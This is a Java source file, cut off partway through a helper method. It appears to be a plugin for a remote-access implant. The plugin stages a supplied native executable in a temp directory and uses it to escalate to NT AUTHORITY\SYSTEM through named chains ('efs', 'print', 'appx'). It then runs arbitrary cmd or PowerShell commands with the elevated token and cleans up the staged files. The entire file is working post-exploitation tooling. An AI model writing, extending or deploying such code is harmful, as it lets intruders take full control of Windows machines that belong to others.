import java.io.ByteArrayOutputStream;
import java.io.EOFException;
import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.lang.reflect.Array;
import java.lang.reflect.Method;
import java.security.MessageDigest;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.Hashtable;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;

/**
 * Windows privilege broker controller plugin (priv.core v1.0.0) for Java 5+ (bytecode 49.0).
 * Launches staged native_helper.exe in HLP_MODE_PRIV_BROKER (mode=6) over persistent RTHP v2 + KV frames.
 * Compiles to a SINGLE .class file with ZERO inner/anonymous classes and ZERO lambdas.
 */
public final class PrivCorePlugin implements Runnable {

    private static final int HLP_MODE_PRIV_BROKER = 6;
    private static final int MSG_ELEVATE = 0x01;
    private static final int MSG_STATUS = 0x02;
    private static final int MSG_EXEC = 0x03;
    private static final int MSG_UNELEVATE = 0x04;
    private static final int MSG_SHUTDOWN = 0x05;

    private static final int DEFAULT_ELEVATE_TIMEOUT_MS = 6500;
    private static final int MAX_ELEVATE_TIMEOUT_MS = 15000;
    private static final int DEFAULT_EXEC_TIMEOUT_MS = 10000;
    private static final int MAX_EXEC_TIMEOUT_MS = 25000;
    private static final int MAX_HELPER_BYTES = 16 * 1024 * 1024;
    private static final int MAX_FRAME_BYTES = 4 * 1024 * 1024;
    private static final String HEX = "0123456789abcdef";

    private static final Method NIO_FILE_TO_PATH;
    private static final Method NIO_PATH_TO_REAL;
    private static final Method NIO_FILES_IS_SYMLINK;
    private static final Object NIO_EMPTY_LINK_OPTS;

    static {
        Method f2p = null;
        Method p2r = null;
        Method isSym = null;
        Object emptyOpts = null;
        try {
            Class pathCls = Class.forName("java.nio.file.Path");
            Class filesCls = Class.forName("java.nio.file.Files");
            Class linkOptCls = Class.forName("java.nio.file.LinkOption");
            Object opts = Array.newInstance(linkOptCls, 0);
            f2p = File.class.getMethod("toPath", new Class[0]);
            p2r = pathCls.getMethod("toRealPath", new Class[]{opts.getClass()});
            isSym = filesCls.getMethod("isSymbolicLink", new Class[]{pathCls});
            emptyOpts = opts;
        } catch (Throwable ignored) {}
        NIO_FILE_TO_PATH = f2p;
        NIO_PATH_TO_REAL = p2r;
        NIO_FILES_IS_SYMLINK = isSym;
        NIO_EMPTY_LINK_OPTS = emptyOpts;
    }

    // Shared singleton broker state across invocations
    private static final Object ELEVATE_GUARD = new Object();
    private static final Object STATE_LOCK = new Object();
    private static boolean elevateInProgress = false;
    private static Process brokerProc = null;
    private static OutputStream brokerStdin = null;
    private static InputStream brokerStdout = null;
    private static File stagedDir = null;
    private static String activeCapabilityId = null;
    private static String activeIdentity = null;
    private static String activeScope = null;
    private static String activeTechnique = null;
    private static String activeExecutorKind = null;
    private static long activeIdleExpiresAt = 0L;
    private static int nextSeq = 1;
    private static byte[] cachedHelperBytes = null;
    private static String cachedHelperSha = null;

    // Worker mode: 1 = drain stderr, 2 = read response frame asynchronously
    private int workerRole;
    private InputStream drainIn;
    private Object[] frameResultHolder;

    public PrivCorePlugin() {
        this.workerRole = 0;
    }

    private PrivCorePlugin(InputStream drainIn) {
        this.workerRole = 1;
        this.drainIn = drainIn;
    }

    private PrivCorePlugin(InputStream brokerIn, Object[] resultHolder) {
        this.workerRole = 2;
        this.drainIn = brokerIn;
        this.frameResultHolder = resultHolder;
    }

    public void run() {
        if (workerRole == 1) {
            byte[] buf = new byte[1024];
            try {
                while (drainIn.read(buf) >= 0) {}
            } catch (Throwable ignored) {}
            return;
        }
        if (workerRole == 2) {
            try {
                frameResultHolder[0] = readFrameBlocking(drainIn);
            } catch (Throwable t) {
                frameResultHolder[1] = t;
            } finally {
                synchronized (frameResultHolder) {
                    frameResultHolder[2] = Boolean.TRUE;
                    frameResultHolder.notifyAll();
                }
            }
        }
    }

    public int hashCode() {
        return 0x50524956;
    }

    public boolean equals(Object obj) {
        if (obj == this) return true;
        if (!(obj instanceof Object[])) return false;
        Object[] ctx = (Object[]) obj;
        if (ctx.length < 1 || !(ctx[0] instanceof String)) return false;
        String op = (String) ctx[0];
        if ("close".equals(op)) {
            shutdownBroker();
            return true;
        }
        if (!"exec".equals(op) || ctx.length < 3) return false;
        if (!(ctx[1] instanceof Map) || !(ctx[2] instanceof Map)) return false;

        Map args = (Map) ctx[1];
        Map out = (Map) ctx[2];
        String action = argStr(args, "action", "").trim().toLowerCase(Locale.ENGLISH);
        try {
            if ("elevate".equals(action)) handleElevate(args, out);
            else if ("status".equals(action)) handleStatus(args, out);
            else if ("exec".equals(action)) handleExec(args, out);
            else if ("unelevate".equals(action)) handleUnelevate(out);
            else setErr(out, "invalid_action", "unknown privilege action: " + action);
        } catch (Throwable t) {
            setErr(out, "exec_failed", t.getClass().getName() + ": " + String.valueOf(t.getMessage()));
        }
        return true;
    }

    private static void handleElevate(Map args, Map out) throws Exception {
        if (!isWindowsOs()) {
            setErr(out, "elevation_unsupported", "Windows privilege escalation requires a Windows target JVM");
            return;
        }

        synchronized (STATE_LOCK) {
            if (elevateInProgress) {
                setErr(out, "worker_busy", "another elevation is already running");
                return;
            }
            if (brokerProc != null && isBrokerAlive()) {
                setErr(out, "already_elevated", "an active elevated capability already exists");
                return;
            }
            cleanupBrokerLocked();
            elevateInProgress = true;
        }

        synchronized (ELEVATE_GUARD) {
            try {
                String chainId = argStr(args, "chain_id", "").trim();
                if (chainId.length() == 0) {
                    setErr(out, "invalid_argument", "chain_id is required");
                    return;
                }
                if (!isKnownChainId(chainId)) {
                    setErr(out, "invalid_argument", "unknown privilege chain: " + chainId);
                    return;
                }
                int timeoutMs = argInt(args, "timeout_ms", DEFAULT_ELEVATE_TIMEOUT_MS);
                if (timeoutMs < 500) timeoutMs = 500;
                if (timeoutMs > MAX_ELEVATE_TIMEOUT_MS) timeoutMs = MAX_ELEVATE_TIMEOUT_MS;

                byte[] helperBytes = resolveHelperBytes(args, out);
                if (helperBytes == null) return;

                File stagedDirLocal = stageHelperBinary(helperBytes, args, out);
                if (stagedDirLocal == null) return;
                File bin = new File(stagedDirLocal, "jvm-priv-broker.exe");

                Process proc = null;
                OutputStream stdin = null;
                InputStream stdout = null;
                try {
                    ProcessBuilder pb = new ProcessBuilder(new String[]{bin.getPath()});
                    proc = pb.start();
                    stdin = proc.getOutputStream();
                    stdout = proc.getInputStream();
                    Thread errDrain = new Thread(new PrivCorePlugin(proc.getErrorStream()), "priv-broker-err");
                    errDrain.setDaemon(true);
                    errDrain.start();

                    byte[] hdr = new byte[36];
                    hdr[0] = 'R'; hdr[1] = 'T'; hdr[2] = 'H'; hdr[3] = 'P';
                    hdr[4] = 2;
                    hdr[5] = (byte) HLP_MODE_PRIV_BROKER;
                    stdin.write(hdr);
                    stdin.flush();

                    Map reqKv = new LinkedHashMap();
                    reqKv.put("chain_id", utf8Bytes(chainId));
                    reqKv.put("timeout_ms", utf8Bytes(String.valueOf(timeoutMs)));
                    if (args.get("chain_payload") instanceof byte[]) {
                        byte[] cp = (byte[]) args.get("chain_payload");
                        if (cp.length > 0) reqKv.put("chain_payload", cp);
                    }

                    int seq;
                    synchronized (STATE_LOCK) {
                        seq = nextSeq++;
                    }
                    writeFrame(stdin, MSG_ELEVATE, seq, reqKv);
                    Object[] resp = readFrameWithTimeout(stdout, timeoutMs + 2500);
                    int respType = ((Integer) resp[0]).intValue();
                    int respSeq = ((Integer) resp[1]).intValue();
                    if (respType != (MSG_ELEVATE | 0x80) || respSeq != seq) {
                        throw new IOException("unexpected broker elevate frame type=" + respType + " seq=" + respSeq);
                    }
                    Map kv = (Map) resp[2];
                    if (!"1".equals(kvStr(kv, "ok", "0"))) {
                        String code = kvStr(kv, "error_code", "chain_failed");
                        if (code.length() == 0) code = "chain_failed";
                        String msg = kvStr(kv, "error_message", "privilege broker elevation failed");
                        setErr(out, code, msg);
                        terminateProcessAndCleanDir(proc, stagedDirLocal);
                        return;
                    }

                    String capId = kvStr(kv, "capability_id", "");
                    if (capId.length() == 0) capId = randomHex(16);
                    String identity = kvStr(kv, "identity", "NT AUTHORITY\\SYSTEM");
                    String scope = kvStr(kv, "scope", "host");
                    String technique = kvStr(kv, "technique", chainId);
                    String execKind = kvStr(kv, "executor_kind", "windows_token");
                    long idleExp = parseLongSafe(kvStr(kv, "idle_expires_at", "0"), 0L);

                    synchronized (STATE_LOCK) {
                        brokerProc = proc;
                        brokerStdin = stdin;
                        brokerStdout = stdout;
                        stagedDir = stagedDirLocal;
                        activeCapabilityId = capId;
                        activeIdentity = identity;
                        activeScope = scope;
                        activeTechnique = technique;
                        activeExecutorKind = execKind;
                        activeIdleExpiresAt = idleExp;
                    }

                    out.put("ok", "1");
                    out.put("status", "elevated");
                    out.put("capability_id", capId);
                    out.put("identity", identity);
                    out.put("scope", scope);
                    out.put("technique", technique);
                    out.put("executor_kind", execKind);
                    out.put("idle_expires_at", new Long(idleExp));
                } catch (Throwable t) {
                    terminateProcessAndCleanDir(proc, stagedDirLocal);
                    String code = (t instanceof IOException && String.valueOf(t.getMessage()).indexOf("timed out") >= 0)
                            ? "elevation_timeout" : "chain_failed";
                    setErr(out, code, t.getClass().getName() + ": " + String.valueOf(t.getMessage()));
                }
            } finally {
                synchronized (STATE_LOCK) {
                    elevateInProgress = false;
                }
            }
        }
    }

    private static void handleStatus(Map args, Map out) {
        String reqCapId = argStr(args, "capability_id", "").trim();
        synchronized (STATE_LOCK) {
            if (reqCapId.length() == 0) {
                if (brokerProc == null || !isBrokerAlive()) {
                    cleanupBrokerLocked();
                    if (elevateInProgress) {
                        out.put("ok", "1");
                        out.put("status", "elevating");
                        out.put("valid", Boolean.FALSE);
                        out.put("busy", Boolean.TRUE);
                        return;
                    }
                    out.put("ok", "1");
                    out.put("status", "none");
                    out.put("valid", Boolean.FALSE);
                    return;
                }
                reqCapId = activeCapabilityId;
            } else {
                if (brokerProc == null || !isBrokerAlive() || !reqCapId.equals(activeCapabilityId)) {
                    if (brokerProc != null && !isBrokerAlive()) cleanupBrokerLocked();
                    setErr(out, "capability_expired", "capability does not exist in this process");
                    out.put("status", "expired");
                    out.put("valid", Boolean.FALSE);
                    return;
                }
            }

            try {
                Map reqKv = new LinkedHashMap();
                reqKv.put("capability_id", utf8Bytes(reqCapId != null ? reqCapId : ""));
                int seq = nextSeq++;
                writeFrame(brokerStdin, MSG_STATUS, seq, reqKv);
                Object[] resp = readFrameWithTimeout(brokerStdout, 4500);
                Map kv = (Map) resp[2];
                if (!"1".equals(kvStr(kv, "ok", "0"))) {
                    String errCode = kvStr(kv, "error_code", "token_stale");
                    String errMsg = kvStr(kv, "error_message", "token validation failed");
                    cleanupBrokerLocked();
                    setErr(out, errCode, errMsg);
                    out.put("status", "expired");
                    out.put("valid", Boolean.FALSE);
                    return;
                }
                String capId = kvStr(kv, "capability_id", activeCapabilityId);
                String identity = kvStr(kv, "identity", activeIdentity);
                String scope = kvStr(kv, "scope", activeScope);
                String tech = kvStr(kv, "technique", activeTechnique);
                String execKind = kvStr(kv, "executor_kind", activeExecutorKind);
                long idleExp = parseLongSafe(kvStr(kv, "idle_expires_at", String.valueOf(activeIdleExpiresAt)), activeIdleExpiresAt);
                activeIdleExpiresAt = idleExp;

                out.put("ok", "1");
                out.put("status", "elevated");
                out.put("valid", Boolean.TRUE);
                out.put("capability_id", capId);
                out.put("identity", identity);
                out.put("scope", scope);
                out.put("technique", tech);
                out.put("executor_kind", execKind);
                out.put("idle_expires_at", new Long(idleExp));
            } catch (Throwable t) {
                cleanupBrokerLocked();
                setErr(out, "executor_lost", "privilege broker IPC failed: " + String.valueOf(t.getMessage()));
                out.put("status", "expired");
                out.put("valid", Boolean.FALSE);
            }
        }
    }

    private static void handleExec(Map args, Map out) {
        String capId = argStr(args, "capability_id", "").trim();
        String command = argStr(args, "cmd", "").trim();
        String cwdArg = argStr(args, "cwd", "").trim();
        String shell = argStr(args, "shell", "auto").trim().toLowerCase(Locale.ENGLISH);
        int timeoutMs = argInt(args, "timeout_ms", DEFAULT_EXEC_TIMEOUT_MS);
        if (timeoutMs < 500) timeoutMs = 500;
        if (timeoutMs > MAX_EXEC_TIMEOUT_MS) timeoutMs = MAX_EXEC_TIMEOUT_MS;

        if (command.length() == 0) {
            setErr(out, "invalid_command", "command is required");
            return;
        }
        if (shell.length() == 0 || "auto".equals(shell) || "cmd".equals(shell)) {
            shell = "cmd";
        } else if (!"powershell".equals(shell)) {
            setErr(out, "invalid_shell", "shell must be auto, cmd, or powershell on Windows");
            return;
        }

        synchronized (STATE_LOCK) {
            if (brokerProc == null || !isBrokerAlive()) {
                cleanupBrokerLocked();
                setErr(out, "capability_expired", "capability does not exist in this process");
                return;
            }
            if (capId.length() > 0 && !capId.equals(activeCapabilityId)) {
                setErr(out, "capability_expired", "capability does not match active session");
                return;
            }
            String effectiveCapId = capId.length() > 0 ? capId : activeCapabilityId;
            String cwd = cwdArg.length() > 0 ? cwdArg : System.getProperty("user.dir", ".");

            try {
                Map reqKv = new LinkedHashMap();
                reqKv.put("capability_id", utf8Bytes(effectiveCapId));
                reqKv.put("cmd", utf8Bytes(command));
                reqKv.put("cwd", utf8Bytes(cwd));
                reqKv.put("shell", utf8Bytes(shell));
                reqKv.put("timeout_ms", utf8Bytes(String.valueOf(timeoutMs)));
                String enc = argStr(args, "encoding", "");
                if (enc.length() > 0) reqKv.put("encoding", utf8Bytes(enc));

                int seq = nextSeq++;
                writeFrame(brokerStdin, MSG_EXEC, seq, reqKv);
                Object[] resp = readFrameWithTimeout(brokerStdout, timeoutMs + 3000);
                Map kv = (Map) resp[2];

                String okStr = kvStr(kv, "ok", "0");
                if (!"1".equals(okStr)) {
                    String errCode = kvStr(kv, "error_code", "exec_failed");
                    if ("token_stale".equals(errCode) || "capability_expired".equals(errCode) || "executor_lost".equals(errCode)) {
                        cleanupBrokerLocked();
                    }
                    setErr(out, errCode, kvStr(kv, "error_message", "elevated execution failed"));
                    if (kv.get("stdout") instanceof byte[]) out.put("stdout", kv.get("stdout"));
                    if (kv.get("stderr") instanceof byte[]) out.put("stderr", kv.get("stderr"));
                    if (kv.containsKey("cwd")) out.put("cwd", kvStr(kv, "cwd", cwd));
                    if (kv.containsKey("backend")) out.put("backend", kvStr(kv, "backend", "windows_token"));
                    if (kv.containsKey("duration_ms")) out.put("duration_ms", kvStr(kv, "duration_ms", "0"));
                    if (kv.containsKey("truncated")) out.put("truncated", kvStr(kv, "truncated", "0"));
                    return;
                }

                byte[] stdoutBytes = extractBytesField(kv, "stdout", "stdout_b64");
                byte[] stderrBytes = extractBytesField(kv, "stderr", "stderr_b64");
                out.put("ok", "1");
                out.put("exit_code", kvStr(kv, "exit_code", "0"));
                out.put("stdout", stdoutBytes);
                out.put("stderr", stderrBytes);
                out.put("cwd", kvStr(kv, "cwd", cwd));
                out.put("backend", kvStr(kv, "backend", "windows_token"));
                out.put("duration_ms", kvStr(kv, "duration_ms", "0"));
                out.put("truncated", kvStr(kv, "truncated", "0"));
                String charset = kvStr(kv, "charset", "");
                if (charset.length() > 0) out.put("charset", charset);
            } catch (Throwable t) {
                cleanupBrokerLocked();
                setErr(out, "executor_lost", "privilege broker exec IPC failed: " + String.valueOf(t.getMessage()));
            }
        }
    }

    private static void handleUnelevate(Map out) {
        synchronized (STATE_LOCK) {
            if (elevateInProgress) {
                setErr(out, "worker_busy", "an elevation is currently running");
                out.put("status", "elevating");
                out.put("retryable", Boolean.TRUE);
                return;
            }
            int released = (brokerProc != null) ? 1 : 0;
            if (brokerStdin != null && isBrokerAlive()) {
                try {
                    Map reqKv = new LinkedHashMap();
                    if (activeCapabilityId != null) reqKv.put("capability_id", utf8Bytes(activeCapabilityId));
                    int seq = nextSeq++;
                    writeFrame(brokerStdin, MSG_UNELEVATE, seq, reqKv);
                    readFrameWithTimeout(brokerStdout, 2000);
                } catch (Throwable ignored) {}
            }
            cleanupBrokerLocked();
            out.put("ok", "1");
            out.put("status", "none");
            out.put("released", new Integer(released));
        }
    }

    private static void shutdownBroker() {
        synchronized (STATE_LOCK) {
            cleanupBrokerLocked();
        }
    }

    private static void cleanupBrokerLocked() {
        if (brokerStdin != null) {
            try {
                writeFrame(brokerStdin, MSG_SHUTDOWN, nextSeq++, new LinkedHashMap());
            } catch (Throwable ignored) {}
            try { brokerStdin.close(); } catch (Throwable ignored) {}
            brokerStdin = null;
        }
        if (brokerStdout != null) {
            try { brokerStdout.close(); } catch (Throwable ignored) {}
            brokerStdout = null;
        }
        if (brokerProc != null) {
            try { brokerProc.destroy(); } catch (Throwable ignored) {}
            brokerProc = null;
        }
        if (stagedDir != null) {
            deleteRecursive(stagedDir);
            stagedDir = null;
        }
        activeCapabilityId = null;
        activeIdentity = null;
        activeScope = null;
        activeTechnique = null;
        activeExecutorKind = null;
        activeIdleExpiresAt = 0L;
    }

    private static void terminateProcessAndCleanDir(Process proc, File dir) {
        if (proc != null) {
            try { proc.destroy(); } catch (Throwable ignored) {}
        }
        if (dir != null) {
            deleteRecursive(dir);
        }
    }

    private static boolean isBrokerAlive() {
        if (brokerProc == null) return false;
        try {
            brokerProc.exitValue();
            return false;
        } catch (IllegalThreadStateException running) {
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    // ==================== Framing Helpers ====================

    private static void writeFrame(OutputStream out, int msgType, int seq, Map kv) throws IOException {
        ByteArrayOutputStream body = new ByteArrayOutputStream();
        body.write(msgType & 0xFF);
        writeBE32(body, seq);
        int count = kv == null ? 0 : kv.size();
        writeBE16(body, count);
        if (kv != null) {
            for (Iterator it = kv.entrySet().iterator(); it.hasNext();) {
                Map.Entry entry = (Map.Entry) it.next();
                byte[] kBytes = utf8Bytes(String.valueOf(entry.getKey()));
                byte[] vBytes = entry.getValue() instanceof byte[] ? (byte[]) entry.getValue() : utf8Bytes(String.valueOf(entry.getValue()));
                writeBE16(body, kBytes.length);
                body.write(kBytes);
                writeBE32(body, vBytes.length);
                if (vBytes.length > 0) body.write(vBytes);
            }
        }
        byte[] bodyBytes = body.toByteArray();
        ByteArrayOutputStream pkt = new ByteArrayOutputStream(4 + bodyBytes.length);
        writeBE32(pkt, bodyBytes.length);
        pkt.write(bodyBytes);
        out.write(pkt.toByteArray());
        out.flush();
    }

    private static Object[] readFrameWithTimeout(InputStream in, int timeoutMs) throws Exception {
        Object[] holder = new Object[3];
        Thread reader = new Thread(new PrivCorePlugin(in, holder), "priv-broker-read");
        reader.setDaemon(true);
        reader.start();
        long deadline = System.currentTimeMillis() + (long) timeoutMs;
        synchronized (holder) {
            while (!Boolean.TRUE.equals(holder[2])) {
                long rem = deadline - System.currentTimeMillis();
                if (rem <= 0L) break;
                holder.wait(rem);
            }
        }
        if (!Boolean.TRUE.equals(holder[2])) {
            throw new IOException("privilege broker response timed out after " + timeoutMs + " ms");
        }
        if (holder[1] instanceof Throwable) {
            Throwable err = (Throwable) holder[1];
            if (err instanceof Exception) throw (Exception) err;
            throw new IOException(String.valueOf(err));
        }
        return (Object[]) holder[0];
    }

    private static Object[] readFrameBlocking(InputStream in) throws IOException {
        byte[] lenBuf = new byte[4];
        readFully(in, lenBuf, 0, 4);
        int bodyLen = readBE32(lenBuf, 0);
        if (bodyLen < 7 || bodyLen > MAX_FRAME_BYTES) {
            throw new IOException("invalid broker frame length: " + bodyLen);
        }
        byte[] body = new byte[bodyLen];
        readFully(in, body, 0, bodyLen);
        int msgType = body[0] & 0xFF;
        int seq = readBE32(body, 1);
        int count = ((body[5] & 0xFF) << 8) | (body[6] & 0xFF);
        int pos = 7;
        Map kv = new LinkedHashMap();
        for (int i = 0; i < count; i++) {
            if (pos + 2 > bodyLen) throw new IOException("truncated broker key len");
            int kLen = ((body[pos] & 0xFF) << 8) | (body[pos + 1] & 0xFF);
            pos += 2;
            if (pos + kLen + 4 > bodyLen) throw new IOException("truncated broker key/val");
            String key = new String(body, pos, kLen, "UTF-8");
            pos += kLen;
            int vLen = readBE32(body, pos);
            pos += 4;
            if (vLen < 0 || pos + vLen > bodyLen) throw new IOException("invalid broker value len");
            byte[] val = new byte[vLen];
            if (vLen > 0) System.arraycopy(body, pos, val, 0, vLen);
            pos += vLen;
            kv.put(key, val);
        }
        return new Object[]{new Integer(msgType), new Integer(seq), kv};
    }

    private static void readFully(InputStream in, byte[] dst, int off, int len) throws IOException {
        int got = 0;
        while (got < len) {
            int n = in.read(dst, off + got, len - got);
            if (n < 0) throw new EOFException("privilege broker closed stdout unexpectedly");
            got += n;
        }
    }

    private static void writeBE16(OutputStream os, int v) throws IOException {
        os.write((v >>> 8) & 0xFF);
        os.write(v & 0xFF);
    }

    private static void writeBE32(OutputStream os, int v) throws IOException {
        os.write((v >>> 24) & 0xFF);
        os.write((v >>> 16) & 0xFF);
        os.write((v >>> 8) & 0xFF);
        os.write(v & 0xFF);
    }

    private static int readBE32(byte[] b, int off) {
        return ((b[off] & 0xFF) << 24)
                | ((b[off + 1] & 0xFF) << 16)
                | ((b[off + 2] & 0xFF) << 8)
                | (b[off + 3] & 0xFF);
    }

    // ==================== Helper Staging & Path Guards ====================

    private static byte[] resolveHelperBytes(Map args, Map out) throws Exception {
        byte[] raw = null;
        if (args.get("helper_bytes") instanceof byte[]) {
            raw = (byte[]) args.get("helper_bytes");
        } else {
            String b64 = argStr(args, "helper_payload_b64", "").trim();
            if (b64.length() > 0) {
                raw = decodeBase64Lenient(b64);
                if (raw == null || raw.length == 0) {
                    setErr(out, "invalid_argument", "invalid helper_payload_b64");
                    return null;
                }
            } else {
                raw = cachedHelperBytes;
            }
        }
        if (raw == null || raw.length == 0 || raw.length > MAX_HELPER_BYTES) {
            setErr(out, "helper_not_available", "helper_bytes or helper_payload_b64 is required");
            return null;
        }
        String expectedSha = argStr(args, "helper_sha256", "").trim().toLowerCase(Locale.ENGLISH);
        String actualSha = sha256Hex(raw).toLowerCase(Locale.ENGLISH);
        if (expectedSha.length() > 0 && !expectedSha.equals(actualSha)) {
            setErr(out, "digest_mismatch", "native helper sha256 mismatch");
            return null;
        }
        cachedHelperBytes = raw;
        cachedHelperSha = actualSha;
        return raw;
    }

    private static File stageHelperBinary(byte[] helperBytes, Map args, Map out) throws Exception {
        String staging = resolveStagingPath(args, out);
        if (staging == null) return null;
        File baseDir = new File(staging);
        File dir = new File(baseDir, "rt-priv-" + randomHex(4));
        if (!dir.mkdirs() && !dir.isDirectory()) {
            setErr(out, "staging_not_writable", "cannot create priv broker staging dir: " + dir.getPath());
            return null;
        }
        String canonDir = canonicalizePath(dir.getPath());
        if (canonDir != null) dir = new File(canonDir);
        File bin = new File(dir, "jvm-priv-broker.exe");
        FileOutputStream fos = new FileOutputStream(bin);
        try {
            fos.write(helperBytes);
        } finally {
            fos.close();
        }
        return dir;
    }

    private static String resolveStagingPath(Map args, Map out) {
        String req = argStr(args, "staging_dir", "").trim();
        String allowedRootsRaw = extractAllowedRoots(args);
        if (req.length() > 0) {
            if (req.indexOf('\0') >= 0) {
                setErr(out, "invalid_argument", "NUL byte in staging_dir");
                return null;
            }
            if (hasAllowedRoots(allowedRootsRaw)) {
                String canon = canonicalizeWithinAllowedRoots(req, allowedRootsRaw);
                if (canon == null) {
                    setErr(out, "path_not_allowed", "staging_dir outside allowed_roots: " + req);
                    return null;
                }
                return canon;
            }
            String canon = canonicalizePath(req);
            return canon != null ? canon : req;
        }
        String tmp = System.getProperty("java.io.tmpdir", "");
        if (tmp.length() == 0) tmp = System.getenv("TEMP");
        if (tmp == null || tmp.length() == 0) tmp = ".";
        if (hasAllowedRoots(allowedRootsRaw)) {
            String canonTmp = canonicalizeWithinAllowedRoots(tmp, allowedRootsRaw);
            if (canonTmp != null) return canonTmp;
            String[] lines = allowedRootsRaw.split("\\r?\\n");
            for (int i = 0; i < lines.length; i++) {
                String root = lines[i].trim();
                if (root.length() > 0) {
                    String canonRoot = canonicalizePath(root);
                    if (canonRoot != null) return canonRoot;
                }
            }
            setErr(out, "path_not_allowed", "no staging directory within allowed_roots");
            return null;
        }
        String canon = canonicalizePath(tmp);
        return canon != null ? canon : tmp;
    }

    private static String extractAllowedRoots(Map args) {
        String raw = argStr(args, "allowed_roots", "");
        if (raw.length() == 0) raw = argStr(args, "_allowed_roots", "");
        return raw;
    }

    private static boolean hasAllowedRoots(String raw) {
        return raw != null && raw.trim().length() > 0;
    }

    private static boolean isExplicitAbsolutePath(String p) {
        if (p == null || p.length() == 0) return false;
        String trimmed = p.trim();
        if (trimmed.length() == 0) return false;
        if (trimmed.startsWith("/") || trimmed.startsWith("\\\\")) return true;
        if (trimmed.length() >= 3 && Character.isLetter(trimmed.charAt(0)) && trimmed.charAt(1) == ':'
                && (trimmed.charAt(2) == '\\' || trimmed.charAt(2) == '/')) {
            return true;
        }
        return new File(trimmed).isAbsolute();
    }

    private static boolean nioIsSymbolicLink(File f) {
        if (f == null || NIO_FILE_TO_PATH == null || NIO_FILES_IS_SYMLINK == null) return false;
        try {
            Object p = NIO_FILE_TO_PATH.invoke(f, new Object[0]);
            return Boolean.TRUE.equals(NIO_FILES_IS_SYMLINK.invoke(null, new Object[]{p}));
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static String tryRealOrCanonicalExisting(File f) {
        if (f == null) return null;
        if (NIO_FILE_TO_PATH != null && NIO_PATH_TO_REAL != null) {
            try {
                Object p = NIO_FILE_TO_PATH.invoke(f, new Object[0]);
                Object real = NIO_PATH_TO_REAL.invoke(p, new Object[]{NIO_EMPTY_LINK_OPTS});
                if (real != null) return real.toString();
            } catch (Throwable ignored) {
                return null;
            }
        }
        if (!f.exists()) return null;
        try {
            return f.getCanonicalPath();
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static String canonicalizePath(String rawPath) {
        if (rawPath == null) return null;
        String trimmed = rawPath.trim();
        if (trimmed.length() == 0 || trimmed.indexOf('\0') >= 0) return null;
        File f = new File(trimmed).getAbsoluteFile();
        String direct = tryRealOrCanonicalExisting(f);
        if (direct != null) return trimTrailingPathSep(direct);
        if (nioIsSymbolicLink(f)) return null;
        List tail = new ArrayList();
        File cur = f;
        while (true) {
            String name = cur.getName();
            File parent = cur.getParentFile();
            if (parent == null) {
                try { return trimTrailingPathSep(f.getCanonicalPath()); } catch (Throwable t) { return null; }
            }
            if (name != null && name.length() > 0) tail.add(0, name);
            cur = parent;
            String ancReal = tryRealOrCanonicalExisting(cur);
            if (ancReal != null) {
                File reb = new File(ancReal);
                for (int i = 0; i < tail.size(); i++) reb = new File(reb, (String) tail.get(i));
                try { return trimTrailingPathSep(reb.getCanonicalPath()); } catch (Throwable t) { return null; }
            }
            if (nioIsSymbolicLink(cur)) return null;
        }
    }

    private static String canonicalizeWithinAllowedRoots(String rawPath, String allowedRootsRaw) {
        if (rawPath == null) return null;
        if (hasAllowedRoots(allowedRootsRaw) && !isExplicitAbsolutePath(rawPath)) return null;
        String canonTarget = canonicalizePath(rawPath);
        if (canonTarget == null) return null;
        if (!hasAllowedRoots(allowedRootsRaw)) return canonTarget;
        String[] lines = allowedRootsRaw.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            String line = lines[i].trim();
            if (line.length() == 0) continue;
            String canonRoot = canonicalizePath(line);
            if (canonRoot != null && pathWithinRoot(canonTarget, canonRoot)) return canonTarget;
        }
        return null;
    }

    private static boolean pathWithinRoot(String canonTarget, String canonRoot) {
        String t = trimTrailingPathSep(canonTarget);
        String r = trimTrailingPathSep(canonRoot);
        boolean isWin = (File.separatorChar == '\\');
        String cmpT = isWin ? t.toLowerCase(Locale.ENGLISH) : t;
        String cmpR = isWin ? r.toLowerCase(Locale.ENGLISH) : r;
        if (cmpT.equals(cmpR)) return true;
        String prefix = (cmpR.endsWith("/") || cmpR.endsWith("\\")) ? cmpR : (cmpR + File.separator);
        return cmpT.startsWith(prefix);
    }

    private static String trimTrailingPathSep(String p) {
        if (p == null || p.length() == 0) return p;
        while (p.length() > 1 && (p.endsWith("/") || p.endsWith("\\"))) {
            if (p.length() == 3 && Character.isLetter(p.charAt(0)) && p.charAt(1) == ':') break;
            if (p.length() == 2 && p.charAt(0) == '\\' && p.charAt(1) == '\\') break;
            p = p.substring(0, p.length() - 1);
        }
        return p;
    }

    private static void deleteRecursive(File f) {
        if (f == null || !f.exists()) return;
        if (f.isDirectory()) {
            File[] children = f.listFiles();
            if (children != null) {
                for (int i = 0; i < children.length; i++) deleteRecursive(children[i]);
            }
        }
        try { f.delete(); } catch (Throwable ignored) {}
    }

    // ==================== General Utilities ====================

    private static boolean isWindowsOs() {
        return System.getProperty("os.name", "").toLowerCase(Locale.ENGLISH).indexOf("win") >= 0;
    }

    private static boolean isKnownChainId(String chainId) {
        return "priv.chain.efs".equals(chainId) || "priv.chain.print".equals(chainId) || "priv.chain.appx".equals(chainId);
    }

    private static byte[] extractBytesField(Map kv, String rawKey, String b64Key) {
        Object raw = kv.get(rawKey);
        if (raw instanceof byte[] && ((byte[]) raw).length > 0) return (byte[]) raw;
        Object b64Obj = kv.get(b64Key);
        if (b64Obj instanceof byte[] && ((byte[]) b64Obj).length > 0) {
            byte[] decoded = decodeBase64Lenient(new String((byte[]) b64Obj));
            if (decoded != null) return decoded;
        }
        return raw instanceof byte[] ? (byte[]) raw : new byte[0];
    }

    private static String kvStr(Map kv, String key, String def) {
        if (kv == null) return def;
        Object v = kv.get(key);
        if (v instanceof byte[]) {
            try { return new String((byte[]) v, "UTF-8"); } catch (Throwable t) { return new String((byte[]) v); }
        }
        if (v == null) return def;
        String s = String.valueOf(v);
        return s.length() == 0 ? def : s;
    }

    private static String argStr(Map args, String key, String def) {
        if (args == null) return def;
        Object v = args.get(key);
        if (v == null) return def;
        if (v instanceof byte[]) {
            byte[] b = (byte[]) v;
            if (b.length == 0) return def;
